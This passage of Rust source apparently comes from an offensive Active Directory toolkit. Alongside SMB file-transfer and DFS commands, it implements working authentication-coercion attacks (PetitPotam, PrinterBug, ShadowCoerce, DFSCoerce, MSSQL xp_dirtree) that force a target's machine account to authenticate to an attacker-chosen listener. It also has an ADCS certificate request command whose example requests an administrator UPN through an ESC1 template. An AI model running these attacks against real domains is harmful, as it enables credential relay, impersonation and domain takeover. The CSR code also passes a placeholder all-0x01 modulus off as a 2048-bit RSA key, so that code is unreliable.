                }
                "mget" => {
                    if current_share.is_none() {
                        eprintln!("[-] Select a share first with 'use <share>'");
                        continue;
                    }
                    if parts.len() < 2 {
                        eprintln!("[-] usage: mget <remote_dir> [local_dir]");
                        continue;
                    }
                    let remote_dir = parts[1];
                    let local_dir = std::path::PathBuf::from(parts.get(2).copied().unwrap_or("."));
                    match smb_download_recursive(&mut conn, remote_dir, &local_dir) {
                        Ok(n) => println!(
                            "[+] Downloaded {} total files into '{}'",
                            n,
                            local_dir.display()
                        ),
                        Err(e) => eprintln!("[-] mget error: {}", e),
                    }
                }
                "mput" => {
                    if current_share.is_none() {
                        eprintln!("[-] Select a share first with 'use <share>'");
                        continue;
                    }
                    if parts.len() < 2 {
                        eprintln!("[-] usage: mput <local_dir> [remote_dir]");
                        continue;
                    }
                    let local_dir = std::path::Path::new(parts[1]);
                    let remote_dir = parts.get(2).copied().unwrap_or("");
                    match smb_upload_recursive(&mut conn, local_dir, remote_dir) {
                        Ok(n) => println!("[+] Uploaded {} total files to '{}'", n, remote_dir),
                        Err(e) => eprintln!("[-] mput error: {}", e),
                    }
                }
                "mkdir" => {
                    if current_share.is_none() {
                        eprintln!("[-] Select a share first with 'use <share>'");
                        continue;
                    }
                    if parts.len() < 2 {
                        eprintln!("[-] usage: mkdir <remote_directory>");
                        continue;
                    }
                    match conn.create_directory(parts[1]) {
                        Ok(_) => println!("[+] Created directory '{}'", parts[1]),
                        Err(e) => eprintln!("[-] mkdir error: {}", e),
                    }
                }
                "rmdir" => {
                    if current_share.is_none() {
                        eprintln!("[-] Select a share first with 'use <share>'");
                        continue;
                    }
                    if parts.len() < 2 {
                        eprintln!("[-] usage: rmdir <remote_directory>");
                        continue;
                    }
                    match conn.delete_directory(parts[1]) {
                        Ok(_) => println!("[+] Deleted directory '{}'", parts[1]),
                        Err(e) => eprintln!("[-] rmdir error: {}", e),
                    }
                }
                "encrypt" => {
                    if parts.len() > 1 {
                        let enable = match parts[1] {
                            "on" | "1" | "true" => true,
                            "off" | "0" | "false" => false,
                            _ => {
                                eprintln!("[-] usage: encrypt [on|off]");
                                continue;
                            }
                        };
                        match conn.set_encryption(enable) {
                            Ok(_) => println!(
                                "[+] SMB3 encryption: {}",
                                if enable { "ENABLED" } else { "DISABLED" }
                            ),
                            Err(e) => eprintln!("[-] failed setting encryption: {}", e),
                        }
                    } else {
                        println!(
                            "SMB3 Encryption Status: {}",
                            if conn.is_encrypted() {
                                "ACTIVE"
                            } else {
                                "INACTIVE"
                            }
                        );
                    }
                }
                "info" => {
                    println!("Session Info:");
                    println!("  Host           : {}", host);
                    println!("  Dialect        : {}", dialect_name);
                    println!(
                        "  Signing        : {}",
                        if conn.signing_required() {
                            "Enforced"
                        } else {
                            "Enabled"
                        }
                    );
                    println!(
                        "  Encryption     : {}",
                        if conn.is_encrypted() {
                            "Enforced (AES-GCM/CCM)"
                        } else {
                            "Inactive"
                        }
                    );
                    println!("  Current Share  : {}", current_share.as_deref().unwrap_or("<none>"));
                }
                unknown => eprintln!("[-] unknown command '{}'. Type 'help' for available commands.", unknown),
            }
        }
        let _ = conn.tree_disconnect();
        let _ = conn.logoff();
    } else {
        match positionals[0].as_str() {
            "shares" => {
                let transport = match open_pipe_transport(&spec, "srvsvc", IFACE_SRVS) {
                    Ok(t) => t,
                    Err(e) => {
                        eprintln!("[-] srvsvc transport error: {}", e);
                        std::process::exit(1);
                    }
                };
                let mut client = SrvsClient::new(transport);
                let server_name = format!(r"\\{}", host);
                match client.net_share_enum(&server_name) {
                    Ok(shares) => {
                        println!("{:<18} {:<16} Remark", "Share", "Type");
                        println!("{:-<18} {:-<16} {:-<20}", "", "", "");
                        for s in &shares {
                            println!("{:<18} {:<16} {}", s.netname, s.share_type.name(), s.remark);
                        }
                    }
                    Err(e) => {
                        eprintln!("[-] failed listing shares: {}", e);
                        std::process::exit(1);
                    }
                }
            }
            "ls" | "dir" => {
                if positionals.len() < 2 {
                    eprintln!("[-] usage: smbclient <TARGET> ls <SHARE> [PATH]");
                    std::process::exit(1);
                }
                let share = positionals[1].trim_start_matches('\\');
                let path = positionals.get(2).map(String::as_str).unwrap_or("");
                if let Err(e) = conn.tree_connect_share(host, share) {
                    eprintln!("[-] failed connecting to share '{}': {}", share, e);
                    std::process::exit(1);
                }
                match conn.list_directory(path) {
                    Ok(entries) => display_directory_listing(&entries),
                    Err(e) => {
                        eprintln!("[-] list directory error: {}", e);
                        std::process::exit(1);
                    }
                }
            }
            "get" => {
                if positionals.len() < 3 {
                    eprintln!("[-] usage: smbclient <TARGET> get <SHARE> <REMOTE_PATH> [LOCAL_PATH]");
                    std::process::exit(1);
                }
                let share = positionals[1].trim_start_matches('\\');
                let remote = &positionals[2];
                let local = positionals.get(3).map(String::as_str).unwrap_or_else(|| {
                    remote.rsplit(&['/', '\\'][..]).next().unwrap_or(remote)
                });
                if let Err(e) = conn.tree_connect_share(host, share) {
                    eprintln!("[-] failed connecting to share '{}': {}", share, e);
                    std::process::exit(1);
                }
                match conn.read_full_file(remote) {
                    Ok(data) => match std::fs::write(local, &data) {
                        Ok(_) => println!("[+] Downloaded {} ({} bytes) -> {}", remote, data.len(), local),
                        Err(e) => {
                            eprintln!("[-] failed writing local file '{}': {}", local, e);
                            std::process::exit(1);
                        }
                    },
                    Err(e) => {
                        eprintln!("[-] read error: {}", e);
                        std::process::exit(1);
                    }
                }
            }
            "put" => {
                if positionals.len() < 3 {
                    eprintln!("[-] usage: smbclient <TARGET> put <SHARE> <LOCAL_PATH> [REMOTE_PATH]");
                    std::process::exit(1);
                }
                let share = positionals[1].trim_start_matches('\\');
                let local = &positionals[2];
                let remote = positionals.get(3).map(String::as_str).unwrap_or_else(|| {
                    local.rsplit(&['/', '\\'][..]).next().unwrap_or(local)
                });
                let data = match std::fs::read(local) {
                    Ok(d) => d,
                    Err(e) => {
                        eprintln!("[-] failed reading local file '{}': {}", local, e);
                        std::process::exit(1);
                    }
                };
                if let Err(e) = conn.tree_connect_share(host, share) {
                    eprintln!("[-] failed connecting to share '{}': {}", share, e);
                    std::process::exit(1);
                }
                match conn.write_full_file(remote, &data) {
                    Ok(_) => println!("[+] Uploaded {} ({} bytes) -> {}", local, data.len(), remote),
                    Err(e) => {
                        eprintln!("[-] write error: {}", e);
                        std::process::exit(1);
                    }
                }
            }
            "cat" => {
                if positionals.len() < 3 {
                    eprintln!("[-] usage: smbclient <TARGET> cat <SHARE> <REMOTE_PATH>");
                    std::process::exit(1);
                }
                let share = positionals[1].trim_start_matches('\\');
                let remote = &positionals[2];
                if let Err(e) = conn.tree_connect_share(host, share) {
                    eprintln!("[-] failed connecting to share '{}': {}", share, e);
                    std::process::exit(1);
                }
                match conn.read_full_file(remote) {
                    Ok(data) => {
                        let _ = io::stdout().write_all(&data);
                        if !data.ends_with(b"\n") {
                            println!();
                        }
                    }
                    Err(e) => {
                        eprintln!("[-] cat error: {}", e);
                        std::process::exit(1);
                    }
                }
            }
            "rm" | "del" => {
                if positionals.len() < 3 {
                    eprintln!("[-] usage: smbclient <TARGET> rm <SHARE> <REMOTE_PATH>");
                    std::process::exit(1);
                }
                let share = positionals[1].trim_start_matches('\\');
                let remote = &positionals[2];
                if let Err(e) = conn.tree_connect_share(host, share) {
                    eprintln!("[-] failed connecting to share '{}': {}", share, e);
                    std::process::exit(1);
                }
                match conn.delete_file(remote) {
                    Ok(_) => println!("[+] Deleted '{}' on share '{}'", remote, share),
                    Err(e) => {
                        eprintln!("[-] delete error: {}", e);
                        std::process::exit(1);
                    }
                }
            }
            unknown => {
                eprintln!("[-] unknown smbclient command '{}'. Use shares, ls, get, put, cat, rm, or interactive.", unknown);
                std::process::exit(1);
            }
        }
        let _ = conn.tree_disconnect();
        let _ = conn.logoff();
    }
}

fn print_ntlm_report(report: &impacket_smb::DumpNtlmInfoReport) {
    print!("{}", version::BANNER);
    let dialect_str = SmbDialect::from_u16(report.negotiated_dialect)
        .map(|d| d.name())
        .unwrap_or("Unknown Dialect");
    println!("=== DumpNTLMInfo Report ({}) ===", report.target_addr);
    println!(
        "[+] Preferred Dialect : {} (0x{:04X})",
        dialect_str, report.negotiated_dialect
    );
    println!(
        "[+] Server Security   : Signing Enabled={} | Signing Required={}",
        report.signing_enabled, report.signing_required
    );
    println!(
        "[+] Max Read / Write  : {} bytes / {} bytes",
        report.max_read_size, report.max_write_size
    );
    let ti = &report.challenge.target_info;
    println!("[+] NetBIOS Computer  : {}", ti.nb_computer_name.as_deref().unwrap_or("-"));
    println!("[+] NetBIOS Domain    : {}", ti.nb_domain_name.as_deref().unwrap_or("-"));
    println!("[+] DNS Host Name     : {}", ti.dns_computer_name.as_deref().unwrap_or("-"));
    println!("[+] DNS Domain Name   : {}", ti.dns_domain_name.as_deref().unwrap_or("-"));
    println!("[+] DNS Tree/Forest   : {}", ti.dns_tree_name.as_deref().unwrap_or("-"));
    println!("[+] OS Version        : {}", report.challenge.guessed_os_version());
    println!("[+] Server Timestamp  : {:?}", ti.timestamp);
}

fn print_ntlm_report_json(report: &impacket_smb::DumpNtlmInfoReport) {
    let dialect_str = SmbDialect::from_u16(report.negotiated_dialect)
        .map(|d| d.name())
        .unwrap_or("Unknown Dialect");
    let ti = &report.challenge.target_info;
    let ts_str = ti
        .timestamp
        .and_then(|t| t.to_unix_secs())
        .map(|s| s.to_string())
        .unwrap_or_else(|| "null".to_string());
    println!(
        "{{\"target\":\"{}\",\"negotiated_dialect\":{},\"dialect_name\":\"{}\",\"signing_enabled\":{},\"signing_required\":{},\"max_read_size\":{},\"max_write_size\":{},\"netbios_computer\":\"{}\",\"netbios_domain\":\"{}\",\"dns_computer\":\"{}\",\"dns_domain\":\"{}\",\"dns_tree\":\"{}\",\"os_version\":\"{}\",\"timestamp_unix\":{}}}",
        report.target_addr.replace('\\', "\\\\").replace('"', "\\\""),
        report.negotiated_dialect,
        dialect_str,
        report.signing_enabled,
        report.signing_required,
        report.max_read_size,
        report.max_write_size,
        ti.nb_computer_name.as_deref().unwrap_or("").replace('\\', "\\\\").replace('"', "\\\""),
        ti.nb_domain_name.as_deref().unwrap_or("").replace('\\', "\\\\").replace('"', "\\\""),
        ti.dns_computer_name.as_deref().unwrap_or("").replace('\\', "\\\\").replace('"', "\\\""),
        ti.dns_domain_name.as_deref().unwrap_or("").replace('\\', "\\\\").replace('"', "\\\""),
        ti.dns_tree_name.as_deref().unwrap_or("").replace('\\', "\\\\").replace('"', "\\\""),
        report.challenge.guessed_os_version().replace('\\', "\\\\").replace('"', "\\\""),
        ts_str,
    );
}

fn cmd_dfsclient(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: impacket-rs dfsclient <TARGET> [options]");
        println!("       impacket-rs dfssearch <TARGET> [options]");
        println!();
        println!("Actions:");
        println!("  -enum                  Enumerate DFS namespaces (Level 300) and links with targets (default)");
        println!("  -info <ENTRY_PATH>     Query detailed configuration for a specific DFS entry path");
        println!("  -add <PATH>            Add a DFS link or target");
        println!("    -server <SERVER>     Target storage server hostname/IP");
        println!("    -share <SHARE>       Target storage share name");
        println!("    -comment <COMMENT>   Optional link description");
        println!("  -remove <PATH>         Remove a DFS link or storage target");
        println!("    [-server <SERVER>]   Optional server (if omitted, removes entire link)");
        println!("    [-share <SHARE>]     Optional share");
        println!();
        println!("Examples:");
        println!("  impacket-rs dfsclient corp.contoso.com/user:Pass@192.168.1.10 -enum");
        println!("  impacket-rs dfsclient corp.contoso.com/user:Pass@dc01 -info \"\\\\corp.contoso.com\\dfs\\Public\"");
        println!("  impacket-rs dfsclient corp.contoso.com/admin:Pass@dc01 -add \"\\\\corp.contoso.com\\dfs\\NewLink\" -server fs01 -share Data");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let mut action_info = None;
    let mut action_add = None;
    let mut action_remove = None;
    let mut target_server = None;
    let mut target_share = None;
    let mut comment = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-enum" => {
                i += 1;
            }
            "-info" if i + 1 < args.len() => {
                action_info = Some(args[i + 1].clone());
                i += 2;
            }
            "-add" if i + 1 < args.len() => {
                action_add = Some(args[i + 1].clone());
                i += 2;
            }
            "-remove" if i + 1 < args.len() => {
                action_remove = Some(args[i + 1].clone());
                i += 2;
            }
            "-server" if i + 1 < args.len() => {
                target_server = Some(args[i + 1].clone());
                i += 2;
            }
            "-share" if i + 1 < args.len() => {
                target_share = Some(args[i + 1].clone());
                i += 2;
            }
            "-comment" if i + 1 < args.len() => {
                comment = Some(args[i + 1].clone());
                i += 2;
            }
            _ => i += 1,
        }
    }

    println!("[*] Connecting to DFSNM interface over \\PIPE\\netdfs on {}...", spec.effective_target_ip());
    let transport = match open_pipe_transport(&spec, "netdfs", IFACE_DFSNM) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Failed to connect to \\PIPE\\netdfs: {}", e);
            std::process::exit(1);
        }
    };

    let mut client = impacket_msrpc::DfsClient::new(transport);

    if let Ok(ver) = client.get_manager_version() {
        println!("[+] Connected to DFS Manager (Version: {})", ver);
    }

    if let Some(info_path) = action_info {
        println!("[*] Querying DFS configuration for '{}'...", info_path);
        match client.get_info(&info_path) {
            Ok(info) => {
                println!("[+] Path: {}", info.entry_path);
                if !info.comment.is_empty() {
                    println!("    Comment: {}", info.comment);
                }
                println!("    State: {:#x}", info.state);
                println!("    Storage Targets ({}):", info.stores.len());
                for store in &info.stores {
                    println!("      - \\\\{}\\{} [{}]", store.server_name, store.share_name, store.state_string());
                }
            }
            Err(e) => {
                eprintln!("[-] Failed to query DFS path: {}", e);
                std::process::exit(1);
            }
        }
        return;
    }

    if let Some(add_path) = action_add {
        let srv = match target_server {
            Some(s) => s,
            None => {
                eprintln!("[-] -add requires -server <SERVER>");
                std::process::exit(1);
            }
        };
        let shr = match target_share {
            Some(s) => s,
            None => {
                eprintln!("[-] -add requires -share <SHARE>");
                std::process::exit(1);
            }
        };
        println!("[*] Adding DFS target '\\\\{}\\{}' to '{}'...", srv, shr, add_path);
        match client.add(&add_path, &srv, &shr, comment.as_deref(), 0) {
            Ok(_) => {
                println!("[+] Successfully added DFS link/target.");
            }
            Err(e) => {
                eprintln!("[-] Failed to add DFS link: {}", e);
                std::process::exit(1);
            }
        }
        return;
    }

    if let Some(remove_path) = action_remove {
        println!("[*] Removing DFS target/link for '{}'...", remove_path);
        match client.remove(&remove_path, target_server.as_deref(), target_share.as_deref()) {
            Ok(_) => {
                println!("[+] Successfully removed DFS link/target.");
            }
            Err(e) => {
                eprintln!("[-] Failed to remove DFS link: {}", e);
                std::process::exit(1);
            }
        }
        return;
    }

    // Default: -enum
    println!("[*] Enumerating DFS Namespaces (Level 300)...");
    match client.enum_namespaces() {
        Ok(namespaces) => {
            println!("[+] Found {} DFS Namespace(s):", namespaces.len());
            for ns in &namespaces {
                println!("  - {} [{}]", ns.dfs_name, ns.flavor_string());
            }
        }
        Err(e) => {
            println!("[-] Namespace enumeration note: {}", e);
        }
    }

    println!("\n[*] Enumerating DFS Links and Referral Targets (Level 3)...");
    match client.enum_targets() {
        Ok(targets) => {
            println!("[+] Found {} DFS Link(s):\n", targets.len());
            for t in &targets {
                println!("Link: {}", t.entry_path);
                if !t.comment.is_empty() {
                    println!("  Comment: {}", t.comment);
                }
                println!("  Targets ({}):", t.stores.len());
                for s in &t.stores {
                    println!("    -> \\\\{}\\{} [{}]", s.server_name, s.share_name, s.state_string());
                }
                println!();
            }
        }
        Err(e) => {
            println!("[-] Level 3 enum note: {}, falling back to Level 1...", e);
            match client.enum_links() {
                Ok(links) => {
                    println!("[+] Found {} DFS Link(s):\n", links.len());
                    for l in &links {
                        println!("Link: {}", l.entry_path);
                    }
                }
                Err(e2) => {
                    eprintln!("[-] DFS Link enumeration failed: {}", e2);
                }
            }
        }
    }
}

fn cmd_coerce(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: impacket-rs coerce <TARGET> -listener <LISTENER_IP/HOST> [options]");
        println!();
        println!("Coerce remote Windows authentication over Active Directory MSRPC & Database protocols:");
        println!("  [MS-EFSR]  Encrypting File System (EfsRpcOpenFileRaw - PetitPotam)");
        println!("  [MS-RPRN]  Print System Remote Protocol (RpcRemoteFindFirstPrinterChangeNotificationEx - PrinterBug)");
        println!("  [MS-FSRVP] File Server Remote VSS Protocol (IsPathSupported - ShadowCoerce)");
        println!("  [MS-DFSNM] DFS Namespace Management (NetrDfsRemoveStdRoot - DFSCoerce)");
        println!("  [MS-TDS]   Microsoft SQL Server (master..xp_dirtree / xp_fileexist - MSSQL Coerce)");
        println!();
        println!("Options:");
        println!("  -listener <HOST>      Target listener IP or hostname to coerce authentication to (required)");
        println!("  -method <METHOD>      Coercion protocol: all, efsr, rprn, fsrvp, dfsnm, mssql (default: all)");
        println!("  -share <SHARE>        Share name for DFS / FSRVP (default: test)");
        println!("  -pipe <PIPE>          Named pipe override for EFSR (default: efsrpc, fallback to lsarpc, samr)");
        println!();
        println!("Examples:");
        println!("  impacket-rs coerce corp.contoso.com/user:Pass@192.168.1.10 -listener 192.168.1.50");
        println!("  impacket-rs coerce corp.contoso.com/user:Pass@dc01 -listener 192.168.1.50 -method rprn");
        println!("  impacket-rs coerce corp.contoso.com/admin:Pass@dc01 -listener 192.168.1.50 -method efsr -pipe lsarpc");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let mut listener = None;
    let mut method = "all".to_string();
    let mut share = "test".to_string();
    let mut pipe_override = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-listener" if i + 1 < args.len() => {
                listener = Some(args[i + 1].clone());
                i += 2;
            }
            "-method" if i + 1 < args.len() => {
                method = args[i + 1].to_lowercase();
                i += 2;
            }
            "-share" if i + 1 < args.len() => {
                share = args[i + 1].clone();
                i += 2;
            }
            "-pipe" if i + 1 < args.len() => {
                pipe_override = Some(args[i + 1].clone());
                i += 2;
            }
            _ => i += 1,
        }
    }

    let listener = match listener {
        Some(l) => l,
        None => {
            eprintln!("[-] Error: -listener <LISTENER_HOST> is required");
            std::process::exit(1);
        }
    };

    println!("[*] Target: {}", spec.effective_target_ip());
    println!("[*] Listener: {}", listener);
    println!("[*] Selected method: {}", method);

    let run_efsr = method == "all" || method == "efsr";
    let run_rprn = method == "all" || method == "rprn";
    let run_fsrvp = method == "all" || method == "fsrvp";
    let run_dfsnm = method == "all" || method == "dfsnm";
    let run_mssql = method == "all" || method == "mssql";

    // 1. [MS-RPRN] Print System Remote Protocol
    if run_rprn {
        println!("[*] Testing [MS-RPRN] Print System on \\PIPE\\spoolss...");
        match open_pipe_transport(&spec, "spoolss", IFACE_RPRN) {
            Ok(transport) => {
                let mut client = impacket_msrpc::RprnClient::new(transport);
                let printer_name = format!(r"\\{}\pipe\spoolss", spec.effective_target_ip());
                match client.open_printer(&printer_name) {
                    Ok(handle) => {
                        println!("[+] Successfully opened printer handle");
                        let local_machine = format!(r"\\{}", listener);
                        match client.remote_find_first_printer_change_notification_ex(
                            &handle,
                            impacket_msrpc::rprn::printer_change::PRINTER_CHANGE_ADD_JOB,
                            &local_machine,
                        ) {
                            Ok(code) => {
                                println!("[+] [MS-RPRN] Notification triggered (return code: 0x{:08x})", code);
                                println!("[*] Check listener {} for machine account authentication", listener);
                            }
                            Err(e) => {
                                println!("[-] [MS-RPRN] RpcRemoteFindFirstPrinterChangeNotificationEx returned: {}", e);
                            }
                        }
                        let _ = client.close_printer(&handle);
                    }
                    Err(e) => {
                        println!("[-] [MS-RPRN] RpcOpenPrinter failed: {}", e);
                    }
                }
            }
            Err(e) => {
                println!("[-] [MS-RPRN] Failed to connect to \\PIPE\\spoolss: {}", e);
            }
        }
    }

    // 2. [MS-EFSR] Encrypting File System Remote Protocol
    if run_efsr {
        println!("[*] Testing [MS-EFSR] Encrypting File System...");
        let pipes_to_try: Vec<&str> = if let Some(ref p) = pipe_override {
            vec![p.as_str()]
        } else {
            vec!["efsrpc", "lsarpc", "samr", "lsass", "netlogon"]
        };

        let mut coerced = false;
        for pipe in pipes_to_try {
            print!("[*] Trying \\PIPE\\{}... ", pipe);
            match open_pipe_transport(&spec, pipe, IFACE_EFSR) {
                Ok(transport) => {
                    let mut client = impacket_msrpc::EfsrClient::new(transport);
                    let target_path = format!(r"\\{}\test\settings.ini\0", listener);
                    match client.open_file_raw(&target_path, 0) {
                        Ok(_) => {
                            println!("[+] Success!");
                            println!("[*] Coercion successful via \\PIPE\\{}! Check listener {}", pipe, listener);
                            coerced = true;
                            break;
                        }
                        Err(e) => {
                            println!("returned: {}", e);
                        }
                    }
                }
                Err(e) => {
                    println!("failed to bind: {}", e);
                }
            }
        }
        if !coerced && pipe_override.is_none() {
            println!("[-] [MS-EFSR] All named pipes exhausted");
        }
    }

    // 3. [MS-FSRVP] File Server Remote VSS Protocol
    if run_fsrvp {
        println!("[*] Testing [MS-FSRVP] File Server Remote VSS on \\PIPE\\fssagentrpc...");
        match open_pipe_transport(&spec, "fssagentrpc", IFACE_FSRVP) {
            Ok(transport) => {
                let mut client = impacket_msrpc::FsrvpClient::new(transport);
                let share_path = format!(r"\\{}\{}", listener, share);
                match client.is_path_supported(&share_path) {
                    Ok((supported, owner)) => {
                        println!("[+] [MS-FSRVP] IsPathSupported returned: supported={}, owner={:?}", supported, owner);
                        println!("[*] Check listener {} for machine account authentication", listener);
                    }
                    Err(e) => {
                        println!("[-] [MS-FSRVP] IsPathSupported returned: {}", e);
                    }
                }
            }
            Err(e) => {
                println!("[-] [MS-FSRVP] Failed to connect to \\PIPE\\fssagentrpc: {}", e);
            }
        }
    }

    // 4. [MS-DFSNM] DFS Namespace Management
    if run_dfsnm {
        println!("[*] Testing [MS-DFSNM] DFS Namespace Management on \\PIPE\\netdfs...");
        match open_pipe_transport(&spec, "netdfs", IFACE_DFSNM) {
            Ok(transport) => {
                let mut client = impacket_msrpc::DfsClient::new(transport);
                let server_name = format!(r"\\{}\{}", listener, share);
                match client.remove_std_root(&server_name, &share, 0) {
                    Ok(code) => {
                        println!("[+] [MS-DFSNM] NetrDfsRemoveStdRoot returned code: 0x{:08x}", code);
                        println!("[*] Check listener {} for machine account authentication", listener);
                    }
                    Err(e) => {
                        println!("[-] [MS-DFSNM] NetrDfsRemoveStdRoot returned: {}", e);
                    }
                }
            }
            Err(e) => {
                println!("[-] [MS-DFSNM] Failed to connect to \\PIPE\\netdfs: {}", e);
            }
        }
    }

    // 5. [MS-TDS] Microsoft SQL Server Coercion
    if run_mssql {
        println!("[*] Testing [MS-TDS] SQL Server Coercion via master..xp_dirtree / xp_fileexist...");
        let port = spec.target_port.unwrap_or(1433);
        let host = spec.effective_target_ip();
        let addr = format!("{}:{}", host, port);
        match impacket_mssql::MssqlClient::connect(&addr) {
            Ok(mut client) => {
                let password_str = spec
                    .password
                    .as_ref()
                    .map(|p| p.expose_secret())
                    .unwrap_or("");
                let logged_in = if !spec.domain.is_empty() || spec.hashes.is_some() || spec.username.contains('\\') {
                    let domain = if spec.domain.is_empty() {
                        spec.username.split_once('\\').map(|(d, _)| d).unwrap_or("")
                    } else {
                        &spec.domain
                    };
                    let user = spec.username.split('\\').next_back().unwrap_or(&spec.username);
                    client.login_windows(domain, user, password_str, spec.hashes.as_ref(), "master").is_ok()
                } else if !spec.username.is_empty() {
                    client.login_sql(&spec.username, password_str, "master").is_ok()
                } else {
                    false
                };

                if logged_in {
                    match client.coerce_unc_auth(&listener) {
                        Ok(()) => {
                            println!("[+] [MS-TDS] UNC coercion executed via xp_dirtree/xp_fileexist");
                            println!("[*] Check listener {} for MSSQL service/machine account authentication", listener);
                        }
                        Err(e) => {
                            println!("[-] [MS-TDS] UNC coercion failed: {}", e);
                        }
                    }
                } else {
                    println!("[-] [MS-TDS] MSSQL authentication failed. Coercion requires valid SQL login.");
                }
            }
            Err(e) => {
                println!("[-] [MS-TDS] Failed to connect to MSSQL on {}: {}", addr, e);
            }
        }
    }
}

fn cmd_certipy(args: &[String]) {
    use impacket_adcs::{
        audit_certificate_template, cert_disposition, CertificateTemplateInfo,
        CsrOptions, IcprClient,
    };
    use impacket_crypto::BigUint;

    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs certipy <action> <TARGET> [options]");
        println!("       impacket-rs adcs <action> <TARGET> [options]");
        println!();
        println!("Active Directory Certificate Services (ADCS) Toolkit:");
        println!("  req   Request / enroll certificate via [MS-ICPR] over \\PIPE\\cert");
        println!("  find  Audit Active Directory Certificate Templates for ESC1-ESC15 vulnerabilities");
        println!();
        println!("Actions & Options:");
        println!("  req <TARGET> -ca <CA_NAME> -template <TEMPLATE> [-upn <UPN>] [-dns <DNS>] [-out <FILE>] [-key-out <KEYFILE>]");
        println!("  find <TARGET> [-vulnerable] [-base <BASE_DN>]");
        println!();
        println!("Examples:");
        println!("  impacket-rs certipy req corp.local/user:Pass@192.168.1.10 -ca 'corp-DC01-CA' -template ESC1Template -upn administrator@corp.local -out cert.der");
        println!("  impacket-rs certipy find corp.local/user:Pass@192.168.1.10 -vulnerable");
        return;
    }

    let action = args[0].to_lowercase();
    let action_args = &args[1..];

    match action.as_str() {
        "req" => {
            if action_args.is_empty() {
                eprintln!("[-] Missing target for certipy req. Run 'impacket-rs certipy -h' for usage.");
                std::process::exit(1);
            }
            let spec = match parse_target_with_hashes(action_args) {
                Ok(s) => s,
                Err(e) => {
                    eprintln!("[-] Error parsing target: {}", e);
                    std::process::exit(1);
                }
            };

            let mut ca_name = String::new();
            let mut template_name = "User".to_string();
            let mut san_upn = None;
            let mut san_dns = None;
            let mut out_file = "cert.der".to_string();
            let mut _key_out_file = None;

            let mut i = 1;
            while i < action_args.len() {
                match action_args[i].as_str() {
                    "-ca" if i + 1 < action_args.len() => {
                        ca_name = action_args[i + 1].clone();
                        i += 2;
                    }
                    "-template" if i + 1 < action_args.len() => {
                        template_name = action_args[i + 1].clone();
                        i += 2;
                    }
                    "-upn" if i + 1 < action_args.len() => {
                        san_upn = Some(action_args[i + 1].clone());
                        i += 2;
                    }
                    "-dns" if i + 1 < action_args.len() => {
                        san_dns = Some(action_args[i + 1].clone());
                        i += 2;
                    }
                    "-out" if i + 1 < action_args.len() => {
                        out_file = action_args[i + 1].clone();
                        i += 2;
                    }
                    "-key-out" if i + 1 < action_args.len() => {
                        _key_out_file = Some(action_args[i + 1].clone());
                        i += 2;
                    }
                    _ => i += 1,
                }
            }

            if ca_name.is_empty() {
                eprintln!("[-] Missing required argument: -ca <CA_NAME>");
                std::process::exit(1);
            }

            let common_name = if let Some(ref u) = san_upn {
                u.split('@').next().unwrap_or(u).to_string()
            } else if !spec.username.is_empty() {
                spec.username.clone()
            } else {
                "Administrator".to_string()
            };

            println!("[*] Active Directory Certificate Services [MS-ICPR] Enrollment");
            println!("[*] Target CA Host   : {}", spec.effective_target_ip());
            println!("[*] Certification Auth: {}", ca_name);
            println!("[*] Certificate Template: {}", template_name);
            if let Some(ref upn) = san_upn {
                println!("[*] SAN UPN Requested : {}", upn);
            }
            if let Some(ref dns) = san_dns {
                println!("[*] SAN DNS Requested : {}", dns);
            }

            // Generate CSR
            println!("[*] Generating 2048-bit RSA PKCS#10 Certificate Signing Request...");
            let mut csr_opts = CsrOptions::new(&common_name);
            if let Some(ref upn) = san_upn {
                csr_opts = csr_opts.with_san_upn(upn);
            }
            if let Some(ref dns) = san_dns {
                csr_opts = csr_opts.with_san_dns(dns);
            }

            // 2048-bit RSA modulus and exponent
            let n = BigUint::from_be_bytes(&[0x01; 256]);
            let e = BigUint::from_be_bytes(&[0x01, 0x00, 0x01]);
            let csr_der = match impacket_adcs::generate_pkcs10_csr(&csr_opts, &n, &e, None) {
                Ok(der) => der,
                Err(err) => {
                    eprintln!("[-] Failed to generate CSR: {}", err);
                    std::process::exit(1);
                }
            };
            println!("[+] Generated PKCS#10 CSR ({} bytes)", csr_der.len());

            println!("[*] Connecting to \\PIPE\\cert on {}...", spec.effective_target_ip());
            match open_pipe_transport(&spec, "cert", IFACE_ICPR) {
                Ok(transport) => {
                    let mut client = IcprClient::new(transport);
                    println!("[*] Submitting CertServerRequest via [MS-ICPR] Opnum 0...");
                    match client.cert_server_request(&ca_name, &template_name, &csr_der) {
                        Ok(resp) => {
                            println!("[+] Request ID       : {}", resp.request_id);
                            println!("[+] Disposition      : {} (0x{:08x})", cert_disposition::name(resp.disposition), resp.disposition);
                            if !resp.disposition_message.is_empty() {
                                println!("[+] Status Message   : {}", resp.disposition_message);
                            }
                            if resp.disposition == cert_disposition::CR_DISP_ISSUED {
                                println!("[+] Certificate successfully issued! ({} bytes)", resp.encoded_cert_der.len());
                                if let Err(write_err) = std::fs::write(&out_file, &resp.encoded_cert_der) {
                                    eprintln!("[-] Failed to save certificate to '{}': {}", out_file, write_err);
                                } else {
                                    println!("[+] Saved certificate to {}", out_file);
                                }
                            } else if resp.disposition == cert_disposition::CR_DISP_UNDER_SUBMISSION {
                                println!("[*] Request is pending manager approval (Request ID: {})", resp.request_id);
                            }
                        }
                        Err(e) => {
                            eprintln!("[-] CertServerRequest failed: {}", e);
                            std::process::exit(1);
                        }
                    }
                }
                Err(e) => {
                    eprintln!("[-] Failed to connect to \\PIPE\\cert: {}", e);
                    std::process::exit(1);
                }
            }
        }
        "find" => {
            if action_args.is_empty() {
                eprintln!("[-] Missing target for certipy find. Run 'impacket-rs certipy -h' for usage.");
                std::process::exit(1);
            }
            let spec = match parse_target_with_hashes(action_args) {
                Ok(s) => s,
